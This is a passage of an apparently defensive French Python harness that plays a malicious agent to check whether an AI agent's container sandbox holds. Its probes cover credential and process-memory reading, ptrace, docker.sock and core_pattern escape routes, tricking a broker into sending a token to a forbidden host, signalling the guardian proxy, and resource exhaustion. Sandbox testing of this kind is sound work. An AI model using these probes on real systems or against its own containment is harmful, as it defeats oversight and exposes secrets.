    """Tente de joindre ip:port en direct, puis par le proxy de nono (CONNECT). Renvoie (verdict, détail)."""
    try:
        with socket.create_connection((ip, port), timeout=delai):
            return AUTORISE, f"connexion directe à {ip}:{port} OUVERTE"
    except OSError as e:
        direct = f"direct : {e.__class__.__name__} ({e})"
    try:
        code, ligne = connect_par_proxy(f"{ip}:{port}", delai)
        if 200 <= code < 300:
            return AUTORISE, f"tunnel ouvert par le proxy vers {ip}:{port} ({ligne})"
        par_proxy = f"proxy : {ligne or code}"
    except Constat:
        par_proxy = "proxy : absent"
    except OSError as e:
        par_proxy = f"proxy : {e.__class__.__name__}"
    return BLOQUE, f"{direct} ; {par_proxy}"


@attaque("R29", "Réseau", "ouvrir un port d'écoute non déclaré (pour se faire joindre)", "élevée",
         "l'agent devient joignable par un port que personne n'a validé")
def r29(c):
    port = 9999 if c.entrant_port != 9999 else 9998
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind(("0.0.0.0", port))
        s.listen(1)
        return AUTORISE, f"écoute ouverte sur le port {port}"
    except OSError as e:
        return BLOQUE, f"bind {port} refusé : {e}"
    finally:
        s.close()


@attaque("R30", "Réseau", "joindre l'agent interrogé directement, sans passer par la porte d'entrée", "élevée",
         "on interroge l'agent sans clé d'accès et sans le filtre des actions")
def r30(c):
    if not c.entrant_ip:
        raise Constat("aucun flux entrant déclaré : l'agent n'écoute sur aucun port")
    return joindre(c.entrant_ip, c.entrant_port, c.delai)


@attaque("R31", "Réseau", "joindre la porte d'entrée depuis le bac à sable", "élevée",
         "un agent passe par la porte pour en interroger un autre, ou attaque la porte elle-même")
def r31(c):
    if not c.porte_ip:
        raise Constat("aucun flux entrant déclaré : pas de porte d'entrée sur ce réseau")
    return joindre(c.porte_ip, c.porte_port, c.delai)


# ====================================================================== SECRETS

@attaque("S01", "Secrets", "trouver la VRAIE clé dans sa variable", "critique",
         "l'appli détient la vraie clé et peut la faire fuir")
def s01(c):
    valeur = os.environ.get(c.variable_secret)
    if valeur is None:
        raise Constat(f"{c.variable_secret} absente de l'environnement")
    if not c.empreinte_vraie_cle:
        raise Constat(f"{masquer(valeur)} — passer --empreinte-vraie-cle pour vérifier que ce n'est pas la vraie")
    if empreinte(valeur) in c.empreinte_vraie_cle:
        return AUTORISE, "la vraie clé est visible par l'appli !"
    return BLOQUE, f"jeton fantôme seulement : {masquer(valeur)}"


@attaque("S02", "Secrets", "trouver la vraie clé dans une autre variable", "critique",
         "l'appli détient la vraie clé et peut la faire fuir")
def s02(c):
    suspects = [k for k in os.environ
                if any(m in k.upper() for m in ("KEY", "TOKEN", "SECRET", "PASSWORD", "PASSWD", "PROXY"))]
    if not c.empreinte_vraie_cle:
        raise Constat(", ".join(suspects) if suspects else "aucune variable ressemblant à un secret")
    fuites = [k for k in os.environ if empreinte(os.environ[k]) in c.empreinte_vraie_cle]
    if fuites:
        return AUTORISE, f"trouvée dans {fuites}"
    return BLOQUE, f"{len(os.environ)} variables examinées ({len(suspects)} suspectes), aucune ne contient la vraie clé"


@attaque("S03", "Secrets", "lire le fichier de la vraie clé", "critique", "l'appli lit la vraie clé sur le disque")
def s03(c):
    if not c.fichier_vraie_cle:
        raise Constat("emplacement de la clé non fourni (--fichier-vraie-cle)")
    return lecture(c.fichier_vraie_cle)


@attaque("S04", "Secrets", "lire l'environnement des autres processus (dont nono)", "critique",
         "l'appli lit les variables d'un autre programme, où pourrait se trouver la clé")
def s04(c):
    pids = autres_processus()
    if not pids:
        raise Constat("aucun autre processus visible : rien à attaquer ici")
    lus, trouve = [], []
    for pid in pids:
        try:
            with open(f"/proc/{pid}/environ", "rb") as f:
                contenu = f.read()
        except OSError:
            continue
        lus.append(f"{pid} ({nom_processus(pid)})")
        if c.empreinte_vraie_cle and any(empreinte(v.split(b"=", 1)[-1]) in c.empreinte_vraie_cle
                                         for v in contenu.split(b"\0") if v):
            trouve.append(pid)
    if trouve:
        return AUTORISE, f"vraie clé trouvée dans l'environnement du processus {trouve}"
    if lus:
        extrait = ", ".join(lus[:3]) + (f" et {len(lus) - 3} autre(s)" if len(lus) > 3 else "")
        return AUTORISE, f"environnement lisible : {extrait} (clé absente, mais rien n'empêche de le lire)"
    return BLOQUE, f"{len(pids)} processus visibles, aucun environnement lisible"


@attaque("S05", "Secrets", "lire la mémoire d'un autre processus (dont nono, qui détient la clé)", "critique",
         "l'appli lit la mémoire du proxy et y vole la vraie clé")
def s05(c):
    pids = autres_processus()
    if not pids:
        raise Constat("aucun autre processus visible : rien à attaquer ici")
    for pid in pids:
        try:
            with open(f"/proc/{pid}/maps") as f:
                zone = next(l.split()[0] for l in f if l.split()[1].startswith("r"))
            debut = int(zone.split("-")[0], 16)
            with open(f"/proc/{pid}/mem", "rb") as f:
                f.seek(debut)
                if f.read(16):
                    return AUTORISE, f"mémoire du processus {pid} ({nom_processus(pid)}) lisible"
        except (OSError, StopIteration, ValueError, IndexError, OverflowError):
            continue
    return BLOQUE, f"mémoire illisible pour les {len(pids)} processus visibles ({', '.join(nom_processus(p) for p in pids[:3])})"


@attaque("S06", "Secrets", "trouver une copie de la clé sur le disque visible", "critique",
         "une copie oubliée de la clé est lisible par l'appli")
def s06(c):
    if not c.empreinte_vraie_cle:
        raise Constat("passer --empreinte-vraie-cle pour reconnaître la clé")
    debut, examines, trouves, vus = time.monotonic(), 0, [], set()
    # La racine elle-même peut être illisible (Landlock) : on part aussi des dossiers habituels
    departs = ["/", "/app", "/etc", "/home", "/root", "/tmp", "/var", "/run", "/opt", "/srv", "/usr/local", "/mnt"]
    for racine, dossiers, fichiers in (x for d in departs for x in os.walk(d, onerror=lambda e: None)):
        if racine in vus or time.monotonic() - debut > 20 or examines > 50000:
            dossiers[:] = []
            continue
        vus.add(racine)
        if racine == "/":
            dossiers[:] = [d for d in dossiers if d not in ("proc", "sys", "dev")]
        for nom in fichiers:
            chemin = os.path.join(racine, nom)
            try:
                if not stat.S_ISREG(os.lstat(chemin).st_mode) or os.lstat(chemin).st_size > 4096:
                    continue
                with open(chemin, "rb") as f:
                    contenu = f.read(4096)
                examines += 1
                if empreinte(contenu) in c.empreinte_vraie_cle:
                    trouves.append(chemin)
            except OSError:
                continue
    if trouves:
        return AUTORISE, f"clé lisible dans : {', '.join(trouves)}"
    return BLOQUE, (f"{examines} petits fichiers lisibles examinés dans {len(vus)} dossier(s) visible(s) : "
                    "aucune copie de la clé")


@attaque("S07", "Secrets", "utiliser des fichiers ou sockets restés ouverts au démarrage", "élevée",
         "un descripteur hérité donne accès à un fichier ou un canal hors du bac à sable")
def s07(c):
    permis = ("/app/data", "/tmp", "/dev/null", "/dev/pts", "/dev/urandom", "/dev/random", "/dev/zero",
              "/proc/self", f"/proc/{os.getpid()}", "pipe:", "/app/controle")
    suspects, canaux = [], []
    for fd in sorted(os.listdir("/proc/self/fd"), key=int):
        try:
            cible = os.readlink(f"/proc/self/fd/{fd}")
        except OSError:
            continue
        if cible.startswith(permis) or cible.startswith(f"/proc/{os.getpid()}/fd"):
            continue
        if cible.startswith(("socket:", "anon_inode:")):
            canaux.append(f"{fd}→{cible}")
        else:
            suspects.append(f"{fd}→{cible}")
    if suspects:
        return AUTORISE, f"descripteur(s) hors du bac à sable : {', '.join(suspects[:5])}"
    detail = "aucun fichier hors du bac à sable parmi les descripteurs ouverts"
    if canaux:
        detail += f" ; canaux hérités à connaître : {', '.join(canaux[:5])}"
    return BLOQUE, detail


def broker():
    """(hôte, port, chemin de base, jeton fantôme) du broker de nono, ou Constat."""
    base = None
    for k, v in os.environ.items():
        if k.endswith("_BASE_URL") and v.startswith("http://"):
            base = v
            break
    if not base:
        raise Constat("pas de broker nono dans ce conteneur (aucune variable *_BASE_URL)")
    u = urllib.parse.urlsplit(base)
    return u.hostname, u.port or 80, u.path.rstrip("/"), base


def requete_brute(hote, port, premiere_ligne, entetes, delai):
    with socket.create_connection((hote, port), timeout=delai) as s:
        s.settimeout(delai)
        s.sendall((premiere_ligne + "\r\n" + "".join(f"{k}: {v}\r\n" for k, v in entetes.items())
                   + "Connection: close\r\n\r\n").encode())
        return lire_reponse(s)


@attaque("S08", "Secrets", "détourner le broker pour qu'il envoie la vraie clé à un autre site", "critique",
         "la vraie clé part vers un serveur choisi par l'attaquant")
def s08(c):
    hote, port, chemin, _ = broker()
    jeton = os.environ.get(c.variable_secret, "")
    essais = [("adresse complète d'un autre site", f"GET {c.url_interdite} HTTP/1.1", {"Host": c.hote_interdit}),
              ("chemin « //autre-site/ »", f"GET //{c.hote_interdit}/ HTTP/1.1", {"Host": f"{hote}:{port}"}),
              ("remontée « ../ » + Host d'un autre site", f"GET {chemin}/../../ HTTP/1.1", {"Host": c.hote_interdit})]
    vus = []
    for libelle, ligne, entetes in essais:
        entetes = dict(entetes, Authorization=f"Bearer {jeton}")
        try:
            rep_brute = requete_brute(hote, port, ligne, entetes, c.delai_temoin)
        except OSError as e:
            vus.append(f"{libelle} : {erreur_courte(e)}")
            continue
        if MARQUE_INTERDITE in rep_brute:
            return AUTORISE, f"{libelle} : le broker a relayé vers le site interdit (avec la vraie clé)"
        vus.append(f"{libelle} : {premiere_ligne(rep_brute)}")
    return BLOQUE, "le broker ne relaie que vers le service autorisé — " + " ; ".join(vus)


@attaque("S09", "Secrets", "utiliser le broker sans le jeton fantôme", "constat", "")
def s09(c):
    hote, port, chemin, _ = broker()
    jeton = os.environ.get(c.variable_secret, "")
    ligne = f"GET {chemin}{c.chemin_test_llm} HTTP/1.1"
    reponses = {}
    for nom, entetes in (("sans jeton", {"Host": f"{hote}:{port}"}),
                         ("avec le jeton", {"Host": f"{hote}:{port}", "Authorization": f"Bearer {jeton}"})):
        try:
            reponses[nom] = premiere_ligne(requete_brute(hote, port, ligne, entetes, c.delai_temoin))
        except OSError as e:
            reponses[nom] = erreur_courte(e)
    sans = reponses["sans jeton"]
    if " 401" in sans or " 407" in sans:
        raise Constat(f"le broker exige le jeton fantôme (sans : {sans} ; avec : {reponses['avec le jeton']})")
    raise Constat(f"le broker relaie même sans jeton (sans : {sans} ; avec : {reponses['avec le jeton']}) : "
                  "dans le bac à sable, tout programme peut utiliser la clé ; acceptable avec une seule appli par bac à sable")


# ====================================================================== ÉVASION

@attaque("E01", "Évasion", "être root de la VM", "critique", "root dans le conteneur = root sur la VM")
def e01(c):
    try:
        with open("/proc/self/uid_map") as f:
            lignes = [l.split() for l in f.read().strip().splitlines()]
        if any(l[0] == "0" and l[1] == "0" for l in lignes):
            return AUTORISE, "uid 0 du conteneur = uid 0 de la VM (pas de user namespace)"
        return BLOQUE, f"uid 0 du conteneur = uid {lignes[0][1]} sur la VM (user namespace)"
    except (OSError, IndexError) as e:
        return BLOQUE, f"uid_map illisible : {e}"


@attaque("E02", "Évasion", "disposer de capacités système", "critique", "l'appli a des pouvoirs d'administration")
def e02(c):
    try:
        with open("/proc/self/status") as f:
            cap = next(l.split()[1] for l in f if l.startswith("CapEff:"))
        return (AUTORISE if int(cap, 16) else BLOQUE), f"CapEff = {cap}"
    except (OSError, StopIteration, ValueError) as e:
        return BLOQUE, f"illisible : {e}"


@attaque("E03", "Évasion", "monter un système de fichiers", "critique", "l'appli remodèle les fichiers qu'elle voit")
def e03(c):
    lc, cible = libc(), "/tmp/agent_mount_test"
    try:
        os.makedirs(cible, exist_ok=True)
        if lc.mount(b"none", cible.encode(), b"tmpfs", 0, None) == 0:
            lc.umount2(cible.encode(), 0)
            return AUTORISE, "mount tmpfs réussi"
        return BLOQUE, f"refusé : {os.strerror(ctypes.get_errno())}"
    except OSError as e:
        return BLOQUE, erreur_courte(e)
    finally:
        try:
            os.rmdir(cible)
        except OSError:
            pass


@attaque("E04", "Évasion", "piloter Docker via docker.sock", "critique", "l'appli prend le contrôle de Docker, donc de la VM")
def e04(c):
    sock = "/var/run/docker.sock"
    if not os.path.exists(sock):
        return BLOQUE, "socket absent du bac à sable"
    try:
        with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as s:
            s.settimeout(3)
            s.connect(sock)
        return AUTORISE, "socket Docker joignable !"
    except OSError as e:
        return BLOQUE, erreur_courte(e)


@attaque("E05", "Évasion", "devenir root (setuid 0)", "critique", "l'appli prend l'identité root")
def e05(c):
    if dans_enfant(lambda: os.setuid(0) is None):
        return AUTORISE, "identité root obtenue"
    return BLOQUE, "refusé : Operation not permitted"


@attaque("E06", "Évasion", "créer un espace de noms (unshare)", "élevée", "première étape classique d'une évasion")
def e06(c):
    lc = libc()
    if dans_enfant(lambda: lc.unshare(0x10000000) == 0):   # CLONE_NEWUSER
        return AUTORISE, "unshare(CLONE_NEWUSER) réussi"
    return BLOQUE, "refusé (seccomp / droits)"


@attaque("E07", "Évasion", "s'attacher à un autre processus (ptrace)", "critique",
         "l'appli prend le contrôle d'un autre programme, par exemple nono")
def e07(c):
    pids = autres_processus()
    if not pids:
        raise Constat("aucun autre processus visible : rien à attaquer ici")
    lc = libc()
    lc.ptrace.argtypes = [ctypes.c_long, ctypes.c_long, ctypes.c_void_p, ctypes.c_void_p]
    lc.ptrace.restype = ctypes.c_long
    erreurs = []
    for pid in pids:
        if lc.ptrace(16, pid, None, None) == 0:          # PTRACE_ATTACH
            try:
                os.waitpid(pid, 0x40000000)              # __WALL
            except OSError:
                pass
            lc.ptrace(17, pid, None, None)               # PTRACE_DETACH : on relâche aussitôt
            return AUTORISE, f"attaché au processus {pid} ({nom_processus(pid)})"
        erreurs.append(os.strerror(ctypes.get_errno()))
    return BLOQUE, f"refusé pour les {len(pids)} processus visibles : {erreurs[0]}"


@attaque("E08", "Évasion", "créer un fichier de périphérique (mknod)", "élevée",
         "l'appli fabrique un accès direct au matériel")
def e08(c):
    chemin = "/tmp/agent_mknod_test"
    try:
        os.mknod(chemin, stat.S_IFCHR | 0o600, os.makedev(1, 1))
        os.remove(chemin)
        return AUTORISE, "périphérique créé (1,1 = /dev/mem)"
    except OSError as e:
        return BLOQUE, erreur_courte(e)


@attaque("E09", "Évasion", "ouvrir en écriture un réglage du noyau (core_pattern)", "critique",
         "technique connue pour exécuter un programme en root sur la VM")
def e09(c):
    try:
        fd = os.open("/proc/sys/kernel/core_pattern", os.O_WRONLY)   # ouvert puis refermé, rien n'est écrit
        os.close(fd)
        return AUTORISE, "réglage du noyau ouvert en écriture (rien n'a été écrit)"
    except OSError as e:
        return BLOQUE, erreur_courte(e)


@attaque("E10", "Évasion", "lire la mémoire du noyau (/dev/mem, /proc/kcore)", "critique",
         "l'appli lit toute la mémoire de la VM")
def e10(c):
    for chemin in ("/dev/mem", "/dev/kmem", "/proc/kcore"):
        try:
            with open(chemin, "rb") as f:
                if f.read(1):
                    return AUTORISE, f"{chemin} lisible"
        except OSError:
            continue
    return BLOQUE, "absents, masqués par Docker ou refusés"


@attaque("E11", "Évasion", "charger un programme dans le noyau (bpf)", "élevée",
         "l'appli fait exécuter son code par le noyau")
def e11(c):
    numero = {"x86_64": 321, "aarch64": 280}.get(platform.machine())
    if numero is None:
        raise Constat(f"architecture {platform.machine()} non prise en charge par ce test")
    lc = libc()
    lc.syscall.restype = ctypes.c_long
    attr = (ctypes.c_uint32 * 4)(2, 4, 4, 1)              # BPF_MAP_TYPE_ARRAY, clé 4, valeur 4, 1 entrée
    fd = lc.syscall(numero, 0, ctypes.byref(attr), ctypes.sizeof(attr))   # BPF_MAP_CREATE
    if fd >= 0:
        os.close(fd)
        return AUTORISE, "objet bpf créé dans le noyau"
    return BLOQUE, f"refusé : {os.strerror(ctypes.get_errno())}"


@attaque("E12", "Évasion", "changer de racine (chroot)", "élevée", "outil classique pour sortir d'un conteneur mal réglé")
def e12(c):
    if dans_enfant(lambda: os.chroot("/tmp") is None):
        return AUTORISE, "chroot réussi"
    return BLOQUE, "refusé : Operation not permitted"


@attaque("E13", "Évasion", "envoyer un signal à nono (pouvoir le tuer ou le suspendre)", "critique",
         "l'appli peut arrêter son gardien : plus de proxy, plus d'audit")
def e13(c):
    pids = autres_processus()
    if not pids:
        raise Constat("aucun autre processus visible : rien à attaquer ici")
    erreurs = []
    for pid in pids:
        try:
            os.kill(pid, signal.SIGCONT)   # sans effet sur un processus qui tourne ; s'il passe, SIGKILL passerait aussi
            return AUTORISE, f"signal accepté par le processus {pid} ({nom_processus(pid)}) : il aurait pu être tué"
        except OSError as e:
            erreurs.append(e.strerror)
    return BLOQUE, f"signal refusé pour les {len(pids)} processus visibles : {erreurs[0]}"


@attaque("E14", "Évasion", "parler à nono par ses sockets internes", "élevée",
         "un canal non prévu permet de commander le gardien ou de lui faire relayer des données")
def e14(c):
    noms = []
    try:
        with open("/proc/net/unix") as f:
            for ligne in f.readlines()[1:]:
                champs = ligne.split()
                if len(champs) >= 8 and champs[7].startswith("@"):
                    noms.append(champs[7])
    except OSError as e:
        raise Constat(f"liste des sockets illisible : {erreur_courte(e)}")
    noms = sorted(set(noms))
    if not noms:
        raise Constat("aucun socket interne (abstrait) visible dans le bac à sable")
    erreurs = []
    for nom in noms:
        try:
            with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as s:
                s.settimeout(2)
                s.connect("\0" + nom[1:])
            return AUTORISE, f"connexion établie au socket interne {nom}"
        except OSError as e:
            erreurs.append(e.strerror or str(e))
    return BLOQUE, f"{len(noms)} socket(s) interne(s) visible(s), connexion refusée : {erreurs[0]}"


# ====================================================================== RESSOURCES

@attaque("X01", "Ressources", "épuiser la mémoire de la VM", "élevée",
         "l'appli peut faire tomber la VM et les autres applis")
def x01(c):
    limite = lire_cgroup("memory.max")
    if limite == "max":
        return AUTORISE, "aucune limite mémoire (pas remplie, pour ne pas faire tomber la VM)"
    if not c.lourd:
        if limite:
            return BLOQUE, f"limite mémoire en place : {int(limite) // 2**20} Mo (--lourd pour la remplir réellement)"
        raise Constat("limite illisible depuis le bac à sable : relancer avec --lourd pour la prouver")
    # Garde-fou : jamais plus des 3/4 de la mémoire libre de la VM (si aucune limite n'arrête l'agent,
    # il s'arrête lui-même avant de gêner la VM, et le dit)
    libre = None
    try:
        with open("/proc/meminfo") as f:
            libre = next(int(l.split()[1]) * 1024 for l in f if l.startswith("MemAvailable:"))
    except (OSError, StopIteration, ValueError):
        pass
    if not limite and not libre:
        raise Constat("ni la limite ni la mémoire libre ne sont lisibles : essai trop risqué, non fait")
    plafond = libre * 3 // 4 if libre else None
    cible = int(limite) + 128 * 2**20 if limite else plafond
    if plafond and cible > plafond:
        cible = plafond
    pid = os.fork()
    if pid == 0:
        blocs = []
        while sum(map(len, blocs)) < cible:
            blocs.append(b"\x01" * (64 * 2**20))
        os._exit(0)
    _, statut = os.waitpid(pid, 0)
    if os.WIFSIGNALED(statut) and os.WTERMSIG(statut) == signal.SIGKILL:
        reglee = f"{int(limite) // 2**20} Mo" if limite else (f"réglée à {c.limite_memoire}" if c.limite_memoire else "valeur illisible")
        return BLOQUE, f"processus arrêté par la limite mémoire du bac à sable ({reglee})"
    if limite:
        return AUTORISE, f"{cible // 2**20} Mo alloués sans être arrêté, malgré une limite annoncée à {int(limite) // 2**20} Mo"
    raise Constat(f"pas arrêté avant {cible // 2**20} Mo (3/4 de la mémoire libre de la VM) ; essai stoppé là pour ne pas "
                  "gêner la VM : la limite du bac à sable, si elle existe, est plus haute que ce que la VM peut offrir")


@attaque("X02", "Ressources", "remplir /tmp", "moyenne", "l'appli sature la mémoire ou le disque de la VM par /tmp")
def x02(c):
    v = os.statvfs("/tmp")
    taille = v.f_blocks * v.f_frsize
    if taille > 2**30:
        return AUTORISE, f"/tmp non limité ({taille // 2**30} Go sur le disque de la VM ; pas rempli)"
    chemin, ecrit, bloc = "/tmp/agent_remplir_test", 0, b"\0" * (4 * 2**20)
    try:
        with open(chemin, "wb") as f:
            while ecrit < taille + 16 * 2**20:
                f.write(bloc)
                f.flush()
                ecrit += len(bloc)
        return AUTORISE, f"{ecrit // 2**20} Mo écrits sans limite"
    except OSError as e:
        return BLOQUE, f"plein à {ecrit // 2**20} Mo (limite de /tmp : {taille // 2**20} Mo) : {e.strerror}"
    finally:
        try:
            os.remove(chemin)
        except OSError:
            pass


@attaque("X03", "Ressources", "relever sa limite de fichiers ouverts", "moyenne",
         "l'appli épuise les descripteurs de fichiers de la VM")
def x03(c):
    souple, dure = resource.getrlimit(resource.RLIMIT_NOFILE)
    if dure == resource.RLIM_INFINITY:
        return AUTORISE, "aucune limite de fichiers ouverts"
    try:
        resource.setrlimit(resource.RLIMIT_NOFILE, (souple, dure + 1))
        resource.setrlimit(resource.RLIMIT_NOFILE, (souple, dure))
        return AUTORISE, f"limite relevée au-delà de {dure}"
    except (ValueError, OSError) as e:
        return BLOQUE, f"limite {dure} non relevable : {e}"


@attaque("X04", "Ressources", "place disponible dans le dossier de données", "constat", "")
def x04(c):
    try:
        v = os.statvfs(c.data_dir)
    except OSError as e:
        raise Constat(f"{c.data_dir} illisible : {erreur_courte(e)}")
    raise Constat(f"pas de quota du système de fichiers ({v.f_bavail * v.f_frsize // 2**30} Go libres sur la VM) : "
                  "la taille des données est surveillée par SAGE (DONNEES_MAX_MO, agent arrêté au-delà par le contrôle de nuit)")


@attaque("X05", "Ressources", "limite de processeur", "constat", "")
def x05(c):
    cpu = lire_cgroup("cpu.max")
    if not cpu:
        raise Constat("illisible depuis le bac à sable")
    q, p = cpu.split()
    raise Constat("aucune limite" if q == "max" else f"{int(q) / int(p):g} processeur(s) au maximum")


@attaque("X06", "Ressources", "épuiser les processus (400 tâches)", "élevée",
         "l'appli bloque la VM en lançant des processus sans fin")
def x06(c):
    cible, arret, taches = 400, threading.Event(), []
    try:
        for _ in range(cible):
            t = threading.Thread(target=arret.wait, daemon=True)
            t.start()
            taches.append(t)
        return AUTORISE, f"{cible} tâches créées sans limite"
    except (RuntimeError, OSError) as e:
        return BLOQUE, f"arrêté à {len(taches)} tâches (limite du bac à sable) : {e}"
    finally:
        arret.set()
        for t in taches:
            t.join(2)


# ====================================================================== ATTAQUER (toutes d'un coup)

def normaliser(texte):
    return texte.lower().replace("é", "e").replace("è", "e").replace("É", "e")


def selection(a):
    choix = CATALOGUE
    if a.categorie:
        voulues = {normaliser(x.strip()) for x in a.categorie.split(",") if x.strip()}
        inconnues = voulues - set(CATEGORIES)
        if inconnues:
            sys.exit(f"catégorie inconnue : {', '.join(sorted(inconnues))} (au choix : {', '.join(CATEGORIES)})")
        choix = [t for t in choix if normaliser(t["categorie"]) in voulues]
    if a.test:
        ids = {x.strip().upper() for x in a.test.split(",") if x.strip()}
        inconnus = ids - {t["id"] for t in CATALOGUE}
        if inconnus:
            sys.exit(f"attaque inconnue : {', '.join(sorted(inconnus))} (voir « agent liste »)")
        choix = [t for t in choix if t["id"] in ids]
    if a.sauf:
        exclus = {x.strip().upper() for x in a.sauf.split(",") if x.strip()}
        choix = [t for t in choix if t["id"] not in exclus]
    return choix


def jouer(t, contexte):
    try:
        observe, detail = t["fonction"](contexte)
        verdict = "INFO" if t["attendu"] == INFO else ("OK" if observe == t["attendu"] else "ÉCHEC")
    except Constat as e:
        observe, detail, verdict = INFO, str(e), "INFO"
    except Exception as e:   # une attaque qui plante ne doit pas arrêter les autres
        observe, detail, verdict = INFO, f"essai impossible : {erreur_courte(e)}", "INFO"
    return {"id": t["id"], "categorie": t["categorie"], "test": t["nom"], "gravite": t["gravite"],
            "attendu": t["attendu"], "observe": observe, "verdict": verdict, "detail": detail, "sens": t["sens"]}


# Les attaques réseau passent leur temps à ATTENDRE : une connexion bloquée ne répond pas, et on attend le délai
# (5 s) pour conclure. Elles ne partagent rien entre elles : elles sont jouées en même temps (même nombre
# d'attaques, mêmes verdicts, résultats dans l'ordre du catalogue). Les autres (fichiers, secrets, évasion,
# ressources) restent l'une après l'autre : certaines changent l'état du processus ou épuisent ses limites.
EN_PARALLELE = {"Réseau"}


def jouer_tout(choix, contexte):
    from concurrent.futures import ThreadPoolExecutor
    resultats = [None] * len(choix)
    paralleles = [i for i, t in enumerate(choix) if t["categorie"] in EN_PARALLELE]
    # D'abord les attaques réseau, ensemble ; puis les autres, seules (rien ne tourne à côté d'elles : les
    # attaques sur les ressources épuisent les processus et la mémoire, elles gêneraient des fils en cours)
    with ThreadPoolExecutor(max_workers=8) as pool:
        for i, r in zip(paralleles, pool.map(lambda i: jouer(choix[i], contexte), paralleles)):
            resultats[i] = r
    for i, t in enumerate(choix):
        if resultats[i] is None:
            resultats[i] = jouer(t, contexte)
    RESULTATS.extend(resultats)


def afficher():
    categorie = None
    for r in RESULTATS:
        if r["categorie"] != categorie:
            categorie = r["categorie"]
            print(f"\n== {categorie} ==")
        marque = {"OK": "[ OK  ]", "ÉCHEC": "[ÉCHEC]", "INFO": "[INFO ]"}[r["verdict"]]
        if r["verdict"] == "INFO":
            quoi = ""
        elif r["verdict"] == "OK":
            quoi = ("bloqué" if r["attendu"] == BLOQUE else "autorisé") + ", comme attendu : "
        else:
            quoi = "devait être " + ("bloqué" if r["attendu"] == BLOQUE else "autorisé") + " : "
        print(f"{marque} {r['id']} {r['test']} — {quoi}{r['detail']}")
        if r["verdict"] == "ÉCHEC" and r["sens"]:
            print(f"          ⚠ gravité {r['gravite']} : {r['sens']}")
    ok = sum(r["verdict"] == "OK" for r in RESULTATS)
    ko = [r for r in RESULTATS if r["verdict"] == "ÉCHEC"]
    critiques = sum(r["gravite"] == "critique" for r in ko)
    print(f"\nBilan : {ok} conforme(s), {len(ko)} échec(s) dont {critiques} critique(s), "
          f"{sum(r['verdict'] == 'INFO' for r in RESULTATS)} info(s)")
    attaques = [r for r in ko if r["gravite"] != "témoin"]
    if not ko:
        print("→ LE BAC À SABLE TIENT")
    elif not attaques:
        print("→ PROTECTIONS OK (aucune attaque n'est passée), MAIS l'agent ne peut pas faire ce qui lui est permis : "
              "voir les TÉMOINS [ÉCHEC]")
    else:
        print("→ LE BAC À SABLE NE TIENT PAS : voir les lignes [ÉCHEC]")
    return len(ko), critiques


def attaquer(argv):
    p = argparse.ArgumentParser(prog="agent attaquer",
                                description="Lance les attaques du catalogue et dit si le bac à sable tient.")
    p.add_argument("--categorie", help="seulement ces catégories : fichiers,reseau,secrets,evasion,ressources")
    p.add_argument("--test", help="seulement ces attaques (ex. R04,S05 ; voir « agent liste »)")
    p.add_argument("--sauf", help="toutes sauf celles-ci (ex. X06)")
    p.add_argument("--lourd", action="store_true", help="attaques lourdes : remplir réellement la mémoire")
    p.add_argument("--data-dir", default="/app/data", help="dossier où l'appli a le droit d'écrire (défaut /app/data)")
    p.add_argument("--url-autorisee", default=os.environ.get("SAGE_URL_AUTORISEE"), required=not os.environ.get("SAGE_URL_AUTORISEE"), help="destination autorisée (flux principal de la fiche)")
    p.add_argument("--url-interdite", default="https://example.com/", help="destination hors allowlist")
    p.add_argument("--ip-llm", default=None, help="adresse IP du service autorisé (attaque R10), fournie par la VM")
    p.add_argument("--variable-secret", default=os.environ.get("SAGE_VARIABLE_SECRET"), required=not os.environ.get("SAGE_VARIABLE_SECRET"), help="variable où l'appli reçoit sa clé")
    p.add_argument("--nom-credential", default=os.environ.get("SAGE_NOM_CREDENTIAL"), required=not os.environ.get("SAGE_NOM_CREDENTIAL"), help="nom du credential nono (<NOM>_BASE_URL)")
    p.add_argument("--chemin-test-llm", default="/v1/models", help="chemin appelé via le broker (témoin R20)")
    p.add_argument("--actions", default="", help="actions permises vers le service autorisé « MÉTHODE /chemin;… » (fiche de l'agent)")
    p.add_argument("--empreinte-vraie-cle", default=None,
                   help="SHA-256 des VRAIES clés (une par flux, séparées par des virgules), calculés sur la VM")
    p.add_argument("--flux2-nom", default=None, help="2e flux de la fiche : son nom (<NOM>_BASE_URL)")
    p.add_argument("--flux2-url", default=None, help="2e flux : destination (https://domaine/)")
    p.add_argument("--flux2-variable", default=None, help="2e flux : variable où l'appli reçoit sa clé")
    p.add_argument("--flux2-actions", default="", help="2e flux : actions permises « MÉTHODE /chemin;… »")
    p.add_argument("--flux2-cle-de-demo", action="store_true", help="2e flux : clé de démo (refus du serveur attendu)")
    p.add_argument("--entrant-ip", default=None, help="agent interrogé : adresse du bac à sable sur son réseau")
    p.add_argument("--entrant-port", type=int, default=0, help="agent interrogé : son port d'écoute déclaré")
    p.add_argument("--porte-ip", default=None, help="agent interrogé : adresse de la porte d'entrée sur son réseau")
    p.add_argument("--porte-port", type=int, default=8443, help="port de la porte d'entrée dans son conteneur")
    p.add_argument("--fichier-vraie-cle", default=None, help="emplacement de la vraie clé (doit être illisible)")
    p.add_argument("--cle-de-demo", action="store_true", help="clé de démo : refus du service attendu (INFO)")
    p.add_argument("--delai", type=float, default=5.0, help="délai pour juger une ATTAQUE bloquée (défaut 5 s)")
    p.add_argument("--delai-temoin", type=float, default=20.0,
                   help="délai laissé aux TÉMOINS et au service (défaut 20 s : un LLM met 1 à 6 s à répondre)")
    p.add_argument("--limite-memoire", default=None, help="limite mémoire réglée pour le bac à sable (affichage seulement, ex. 2g)")
    p.add_argument("--json", default=None, help="écrire aussi le rapport en JSON dans ce fichier")
    a = p.parse_args(argv)
    # une empreinte par flux (séparées par des virgules) : aucune des vraies clés ne doit être trouvée
    a.empreinte_vraie_cle = {x.strip() for x in (a.empreinte_vraie_cle or "").lower().split(",") if x.strip()} or None
    a.flux2_actions = [x.strip() for x in a.flux2_actions.split(";") if x.strip()]
    a.hote_interdit = urllib.parse.urlsplit(a.url_interdite).hostname
    a.hote_autorise = urllib.parse.urlsplit(a.url_autorisee).hostname
    a.actions = [x.strip() for x in a.actions.split(";") if x.strip()]
    global HOTE_AUTORISE
    HOTE_AUTORISE = a.hote_autorise
    a.passerelle = passerelle()

    choix = selection(a)
    print(f"agent_malveillant.py {VERSION_AGENT} — l'agent infiltré attaque le bac à sable")
